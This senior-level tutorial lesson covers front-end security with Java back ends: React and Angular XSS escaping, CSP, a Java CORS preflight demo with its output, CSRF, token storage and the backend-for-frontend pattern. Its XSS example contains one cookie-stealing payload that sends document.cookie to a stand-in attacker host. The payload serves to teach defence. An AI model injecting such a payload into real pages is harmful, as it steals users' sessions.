---
level: Senior
summary: Front-end security and integration with Java back ends, XSS and how React and Angular escape output, Content Security Policy, CORS preflights demonstrated against a JDK HTTP server in a CI-checked program, CSRF with cookies, where to keep tokens, the backend-for-frontend pattern with Spring, and API contracts.
objectives:
  - Prevent XSS with framework escaping, sanitisation and CSP
  - Configure CORS and CSRF correctly between a SPA and a Java API
  - Choose a safe token storage and session design
related: [spring-security/04-sessions-csrf-headers-and-cors.md, spring-security/06-oauth2-login-and-clients.md, microservices/02-api-contracts-and-versioning.md]
refs: [owasp-xss, mdn-csp, mdn-cors, owasp-csrf, ss-cors]
---
# Front-end security and Java back ends

## XSS

Cross-site scripting runs an attacker's script in your page, with full access to the user's session. Frameworks prevent most of it by **escaping** everything they interpolate:

```jsx
const comment = '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">';

<p>{comment}</p>                                     // React escapes: rendered as harmless text
<p dangerouslySetInnerHTML={{ __html: comment }} />   // executes the attacker's code
<a href={userUrl}>profile</a>                        // React 19 replaces javascript: URLs (below); still validate schemes yourself
```

```typescript
// Angular escapes interpolation and sanitises [innerHTML] automatically
@Component({ template: `<p>{{ comment }}</p> <div [innerHTML]="html"></div>` })
// bypassSecurityTrustHtml(...) switches the sanitiser off: treat every use as a security review item
```

Observed with React 19.3.1's server renderer, a `javascript:` link is neutralised:

```text title="Observed: renderToString(<a href=\"javascript:alert(1)\">x</a>), React 19.3.1"
<a href="javascript:throw new Error(&#x27;React has blocked a javascript: URL as a security precaution.&#x27;)">x</a>
```

The holes are the escape hatches: `dangerouslySetInnerHTML`, `bypassSecurityTrust*`, direct `innerHTML` and `eval` in your own code or in third-party scripts. If you must render user HTML (rich text), sanitise it with DOMPurify on the client and a server-side sanitiser (OWASP Java HTML Sanitizer) before storing.

**Content Security Policy** is the second layer: even if a script is injected, the browser refuses to run it.

```text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none';
  base-uri 'none'; frame-ancestors 'none'; connect-src 'self' https://api.example.com
```

Spring Security sets it with `headers(h -> h.contentSecurityPolicy(...))` ([headers](../spring-security/04-sessions-csrf-headers-and-cors.md)). Start with `Content-Security-Policy-Report-Only` to find violations before enforcing.

## CORS, demonstrated

A page on `https://shop.example.com` calling `https://api.example.com` is cross-origin. For non-simple requests (JSON bodies, custom headers, credentials) the browser first sends a **preflight** `OPTIONS` request, and only sends the real request if the server's answer allows it:

```java title="CorsPreflight.java"
import com.sun.net.httpserver.HttpServer;
import java.net.InetSocketAddress;
import java.net.URI;
import java.net.http.*;
import java.util.Set;

/** What a browser does before a cross-origin API call with JSON and credentials, and how the server's answers decide the outcome. */
public class CorsPreflight {
    static final Set<String> ALLOWED = Set.of("https://shop.example.com");

    public static void main(String[] args) throws Exception {
        HttpServer server = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        server.createContext("/api/orders", ex -> {
            String origin = ex.getRequestHeaders().getFirst("Origin");
            var h = ex.getResponseHeaders();
            if (origin != null && ALLOWED.contains(origin)) {          // echo one allowed origin, never "*" with credentials
                h.add("Access-Control-Allow-Origin", origin);
                h.add("Access-Control-Allow-Credentials", "true");
                h.add("Vary", "Origin");
            }
            if (ex.getRequestMethod().equals("OPTIONS")) {             // preflight: no body, just permissions
                if (origin != null && ALLOWED.contains(origin)) {
                    h.add("Access-Control-Allow-Methods", "GET, POST");
                    h.add("Access-Control-Allow-Headers", "Content-Type, X-XSRF-TOKEN");
                    h.add("Access-Control-Max-Age", "600");
                }
                ex.sendResponseHeaders(204, -1);
            } else {
                byte[] body = "{\"created\":true}".getBytes();
                ex.sendResponseHeaders(201, body.length); ex.getResponseBody().write(body);
            }
            ex.close();
        });
        server.start();
        String url = "http://127.0.0.1:" + server.getAddress().getPort() + "/api/orders";
        HttpClient client = HttpClient.newHttpClient();
        for (String origin : new String[] {"https://shop.example.com", "https://evil.example.net"}) {
            HttpResponse<Void> pre = client.send(HttpRequest.newBuilder(URI.create(url))
                .method("OPTIONS", HttpRequest.BodyPublishers.noBody())
                .header("Origin", origin)
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "content-type,x-xsrf-token").build(), HttpResponse.BodyHandlers.discarding());
            String allowOrigin = pre.headers().firstValue("Access-Control-Allow-Origin").orElse("(none)");
            String allowHeaders = pre.headers().firstValue("Access-Control-Allow-Headers").orElse("(none)");
            boolean browserProceeds = origin.equals(allowOrigin) && allowHeaders.toLowerCase().contains("x-xsrf-token");
            System.out.println("Origin " + origin);
            System.out.println("  preflight " + pre.statusCode() + ", Allow-Origin: " + allowOrigin + ", Allow-Headers: " + allowHeaders);
            System.out.println("  browser sends the POST: " + browserProceeds);
        }
        server.stop(0);
    }
}
```

```text title="Output"
Origin https://shop.example.com
  preflight 204, Allow-Origin: https://shop.example.com, Allow-Headers: Content-Type, X-XSRF-TOKEN
  browser sends the POST: true
Origin https://evil.example.net
  preflight 204, Allow-Origin: (none), Allow-Headers: (none)
  browser sends the POST: false
```

```mermaid
sequenceDiagram
    %% narration: Before a cross-origin POST with JSON and a CSRF header, the browser sends a preflight OPTIONS request with the origin and
    %% narration: the method and headers it wants. The API answers with the allowed origin, methods and headers. Only if they match does the
    %% narration: browser send the real POST with cookies, and only then can the page read the response.
    participant P as page on shop.example.com
    participant B as browser
    participant A as Spring API on api.example.com
    P->>B: fetch POST with JSON and X-XSRF-TOKEN, credentials include
    B->>A: OPTIONS, Origin and Access-Control-Request-Method POST
    A-->>B: 204, Allow-Origin shop.example.com, Allow-Credentials true, Allow-Headers
    B->>A: POST with cookies
    A-->>B: 201 with Allow-Origin
    B-->>P: response readable by the page
```

- **CORS is enforced by the browser to protect users**, not by the server. It is not authentication: curl ignores it.
- Never reflect any origin or use `*` with credentials. Allow an explicit list, add `Vary: Origin`, and cache preflights with `Max-Age`.
- In Spring, configure a `CorsConfigurationSource` and enable `http.cors(...)` so preflights are answered before authentication rejects them ([Spring Security CORS](../spring-security/04-sessions-csrf-headers-and-cors.md)).
- Easiest of all: serve the SPA and API from the **same origin** (a reverse proxy routing `/api` to Spring), and CORS disappears.

## Tokens, cookies and CSRF

| Design | XSS impact | CSRF | Notes |
|---|---|---|---|
| Access token in `localStorage` | Script can steal it | Not affected | Simple, but any XSS leaks long-lived credentials |
| Token in memory, refresh via cookie | Script can use it while the page is open | Refresh endpoint needs protection | Better; tokens still reachable by injected script |
| **Session cookie** `HttpOnly; Secure; SameSite=Lax` via a **backend-for-frontend** | Script cannot read it | Needs CSRF protection for state-changing requests | Recommended for browser apps |

The **backend-for-frontend** (BFF) pattern: a Spring app (often Spring Cloud Gateway with OAuth2 login) does the OAuth flow as a confidential client, keeps tokens server-side, gives the browser only an `HttpOnly` session cookie, and relays API calls with the token attached ([OAuth2 login and clients](../spring-security/06-oauth2-login-and-clients.md)). With cookies, enable CSRF protection: Spring's `CookieCsrfTokenRepository` sets an `XSRF-TOKEN` cookie that Angular's `HttpClient` reads and echoes as `X-XSRF-TOKEN` automatically for mutating requests to relative (same-origin) URLs; in React, add the header in your fetch wrapper.

## API contracts

Generate TypeScript clients and types from the Spring API's OpenAPI document (springdoc-openapi plus openapi-generator or orval) so a renamed field breaks the front-end build, not production. Remember the long-id trap from [lesson 1](01-javascript-for-java-developers.md), and version APIs compatibly ([API contracts](../microservices/02-api-contracts-and-versioning.md)).

## Interview angle

??? question "How do React and Angular protect against XSS, and where do they not?"
    Both escape interpolated values, and Angular also sanitises bound HTML, URLs and styles. The gaps are explicit escape hatches (dangerouslySetInnerHTML, bypassSecurityTrust, direct innerHTML), unsafe URLs, and third-party scripts. Add a strict Content Security Policy with nonces as defence in depth.

??? question "Explain a CORS preflight."
    For cross-origin requests that are not simple (JSON content type, custom headers, credentials), the browser first sends OPTIONS with the origin and the intended method and headers. The server must answer with matching Access-Control-Allow headers; only then does the browser send the real request and let the page read the response. CORS protects users in browsers and is not server-side access control.

??? question "Where should a browser app keep its tokens?"
    Preferably nowhere: use a backend-for-frontend that holds tokens server-side and gives the browser an HttpOnly, Secure, SameSite session cookie, with CSRF protection for state-changing requests. Tokens in localStorage are readable by any injected script.
